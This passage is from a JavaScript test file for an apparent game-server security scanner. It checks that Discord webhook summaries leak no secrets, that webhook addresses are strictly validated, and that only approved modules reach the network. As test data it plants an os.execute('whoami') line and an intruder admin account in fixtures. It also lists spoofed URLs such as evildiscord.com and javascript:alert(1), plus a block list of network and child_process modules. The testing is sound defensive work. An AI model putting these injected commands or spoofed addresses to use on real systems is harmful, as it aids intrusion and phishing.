      assert.ok(!fs.existsSync(path.join(live.resources, 'hello')) && refused.out.includes('refresh'), 'one that is not started can be, and a refusal does not use up an answer');
    } finally {
      await fx.close();
      live.remove();
    }
  });

  await test('the Discord summary carries scores, counts and resource names, and nothing else', async () => {
    const server = makeServer();
    try {
      const kept = engine.changes.baseline(await run(server), null);
      fs.appendFileSync(path.join(server.resources, 'hello', 'server.lua'), "os.execute('whoami')\n");
      put(server.base, 'txData/admins.json', JSON.stringify([{ name: 'owner', master: true, permissions: [] }, { name: 'intruder', master: true, permissions: [] }]));
      const result = await run(server, { baseline: kept, redact: false });
      const body = webhook.payload(result, t);
      const sent = JSON.stringify(body);
      assert.strictEqual(body.embeds.length, 1, 'one message, one embed');
      assert.deepStrictEqual(body.allowed_mentions, { parse: [] }, 'the message can mention nobody');
      for (const name of ['hello', 'tools', 'reports']) assert.ok(sent.includes('`' + name + '`'), name);
      assert.ok(body.embeds[0].description.includes('Overall score: ' + result.score));
      const banned = SECRETS.concat(['os.execute', 'whoami', 'server.lua', 'client.lua', 'fxmanifest', 'intruder', 'owner', server.base, server.base.replace(/\\/g, '\\\\'), 'vscan-server-', 'discord.com']);
      for (const text of banned) assert.ok(!sent.includes(text), 'the summary must not carry ' + text);
      for (const f of everyFinding(result)) {
        assert.ok(!sent.includes(f.id), 'not even the identifier of a warning');
        if (f.snippet.length > 8) assert.ok(!sent.includes(f.snippet.slice(0, 20)), 'no code');
      }
      assert.ok(sent.includes('The txAdmin administrators changed.'), 'that the list changed is said, the names are not');

      // hundreds of resources with awkward names still fit, and say how many were left out
      const many = Object.assign({}, result, {
        resources: Array.from({ length: 400 }, (unused, i) => Object.assign({}, byName(result, 'tools'), { name: (i === 0 ? '@everyone`\n**x** ' : '') + 'resource-with-a-very-long-name-' + 'n'.repeat(60) + i })),
      });
      many.changes = Object.assign({}, result.changes, { added: many.resources.map((r) => r.name), changed: many.resources.map((r) => ({ name: r.name })) });
      const big = webhook.payload(many, t).embeds[0];
      const size = big.title.length + big.description.length + big.footer.text.length + big.fields.reduce((n, f) => n + f.name.length + f.value.length, 0);
      assert.ok(size <= webhook.LIMIT.embed, 'a whole message is at most ' + webhook.LIMIT.embed + ' characters, this one is ' + size);
      assert.strictEqual(big.fields.length, 2);
      for (const field of big.fields) assert.ok(field.value.length <= webhook.LIMIT.field && field.name.length <= 256, field.value.length + ' characters in one field');
      assert.ok(/and \d+ more$/.test(big.fields[0].value), big.fields[0].value.slice(-40));
      assert.ok(!/`[^`]*\n[^`]*`/.test(big.fields[0].value.split('\n')[0]) && !big.fields[0].value.includes('``'), 'a name cannot break out of its code span');

      for (const lang of i18n.LANGUAGES) {
        const other = webhook.payload(result, i18n.translator(lang, engine.catalog.listed)).embeds[0];
        assert.ok(other.fields.every((f) => f.name && f.value && f.value.length <= webhook.LIMIT.field), lang);
      }
    } finally {
      server.remove();
    }
  });

  await test('the summary only ever goes to a Discord webhook, with one retry', async () => {
    const good = ['https://discord.com/api/webhooks/123456789012345678/abc-DEF_123', 'https://discordapp.com/api/webhooks/1/a', 'https://canary.discord.com/api/v10/webhooks/1/a/', 'https://ptb.discord.com/api/webhooks/1/a'];
    const bad = [
      '', null, undefined, 'discord.com/api/webhooks/1/a', 'http://discord.com/api/webhooks/1/a', 'https://example.invalid/api/webhooks/1/a',
      'https://discord.com.example.invalid/api/webhooks/1/a', 'https://discord.com@example.invalid/api/webhooks/1/a', 'https://example.invalid/?x=https://discord.com/api/webhooks/1/a',
      'https://discord.com:8443/api/webhooks/1/a', 'https://discord.com/api/webhooks/1', 'https://discord.com/api/webhooks/x/a', 'https://discord.com/api/webhooks/1/a/../../users/@me',
      'https://discord.com/api/webhooks/1/a/slack', 'https://evildiscord.com/api/webhooks/1/a', 'file:///c:/x', 'javascript:alert(1)',
    ];
    for (const url of good) assert.ok(webhook.target(url), url);
    for (const url of bad) assert.strictEqual(webhook.target(url), null, String(url));
    assert.deepStrictEqual(await post.deliver('https://example.invalid/hook', {}), { ok: false, reason: 'address' }, 'another address is refused before anything is sent');

    const cases = [
      [[204], true, 1],
      [[500, 204], true, 2],
      [[0, 200], true, 2],
      [[429, 429], false, 2],
      [[0, 0], false, 2],
      [[404], false, 1],
      [[401], false, 1],
      [[500, 500, 204], false, 2],
    ];
    for (const [statuses, ok, attempts] of cases) {
      const net = fakeRequest(statuses);
      const sent = await post.deliver(good[0], { content: 'x' }, { request: net.request, wait: 0 });
      assert.deepStrictEqual([sent.ok, net.calls.length], [ok, attempts], statuses.join(','));
      if (!ok) assert.ok(!String(sent.reason).includes('abc-DEF_123'), 'the reason never repeats the address');
    }
  });

  await test('inside the server the summary is off unless switched on, and can never break a scan', () => {
    const server = makeServer();
    const admin = { id: '1', allowed: true };
    const scanWith = (config, answer) => {
      const calls = [];
      const b = bench(server.resources, {
        config,
        post: (url, body, done) => {
          calls.push({ url, body });
          if (answer === 'throw') throw new Error('no network');
          done(Array.isArray(answer) ? answer[calls.length - 1] : answer);
        },
      });
      const started = b.service.call(admin, 'start', {});
      b.turn();
      const kept = b.service.result(started.id);
      b.cleanup();
      return { calls, kept, logged: b.logged.join('\n') };
    };
    try {
      assert.strictEqual(scanWith({}, 204).calls.length, 0, 'off by default');
      assert.strictEqual(scanWith({ webhook: { url: FAKE_HOOK } }, 204).calls.length, 0, 'an address alone does not switch it on');
      assert.strictEqual(scanWith({ webhook: { enabled: 'true', url: FAKE_HOOK } }, 204).calls.length, 0);
      const wrong = scanWith({ webhook: { enabled: true, url: 'https://example.invalid/hook' } }, 204);
      assert.ok(wrong.calls.length === 0 && wrong.logged.includes('not a Discord webhook') && wrong.kept);

      const once = scanWith({ webhook: { enabled: true, url: FAKE_HOOK } }, 204);
      assert.strictEqual(once.calls.length, 1, 'one message for one scan');
      assert.strictEqual(once.calls[0].url, FAKE_HOOK);
      assert.ok(once.calls[0].body.embeds[0].description.includes('Overall score') && once.logged.includes('Summary sent'));
      assert.ok(!once.logged.includes('FAKE-fixture-token'), 'the address is never written to the console');

      const retried = scanWith({ webhook: { enabled: true, url: FAKE_HOOK } }, [503, 204]);
      assert.strictEqual(retried.calls.length, 2);
      const failing = scanWith({ webhook: { enabled: true, url: FAKE_HOOK } }, [0, 0, 0]);
      assert.ok(failing.calls.length === 2 && failing.kept && failing.logged.includes('could not be sent'), 'one retry, then it gives up and the scan stands');
      const refused = scanWith({ webhook: { enabled: true, url: FAKE_HOOK } }, 404);
      assert.strictEqual(refused.calls.length, 1, 'a wrong address is not tried twice');
      const broken = scanWith({ webhook: { enabled: true, url: FAKE_HOOK } }, 'throw');
      assert.ok(broken.kept && broken.kept.totals.resources === 3, 'a failure while sending leaves the result untouched');
    } finally {
      server.remove();
    }
  });

  await test('only the places meant to reach the network do', () => {
    const modules = /require\(\s*['"](?:node:)?(https?|http2|net|tls|dgram|dns|child_process|worker_threads)['"]\s*\)/g;
    const allowed = { 'io/post.js': ['https'], 'io/quarantine.js': ['http'], 'io/pool.js': ['worker_threads'], 'io/worker.js': ['worker_threads'] };
    const files = ['scan.js'].concat(...['engine', 'rules', 'io', 'lib', 'report', 'resource'].map((dir) => walk(path.join(ROOT, dir), []).map((file) => path.relative(ROOT, file).replace(/\\/g, '/'))));
    for (const file of files.filter((name) => name.endsWith('.js'))) {
      const code = fs.readFileSync(path.join(ROOT, file), 'utf8');
      const used = [...new Set([...code.matchAll(modules)].map((m) => m[1]))].sort();
      assert.deepStrictEqual(used, allowed[file] || [], file);
    }
    for (const file of files.filter((name) => /^resource\/[^/]+\.(?:js|lua)$/.test(name))) {
      const sends = /PerformHttpRequest/.test(fs.readFileSync(path.join(ROOT, file), 'utf8'));
      assert.strictEqual(sends, file === 'resource/server.js', file);
    }
    const panel = fs.readFileSync(path.join(ROOT, 'resource', 'ui', 'app.js'), 'utf8');
    assert.deepStrictEqual(panel.match(/\bfetch\([^,]+/g), ["fetch(base + '/' + route"], 'the panel talks to its own resource and nobody else');
    assert.ok(!/XMLHttpRequest|WebSocket|sendBeacon|EventSource|\.src\s*=|\.href\s*=/.test(panel));
    assert.strictEqual(JSON.parse(fs.readFileSync(path.join(ROOT, 'config.example.json'), 'utf8')).webhook.enabled, false, 'the example configuration ships with the summary off');
  });
};
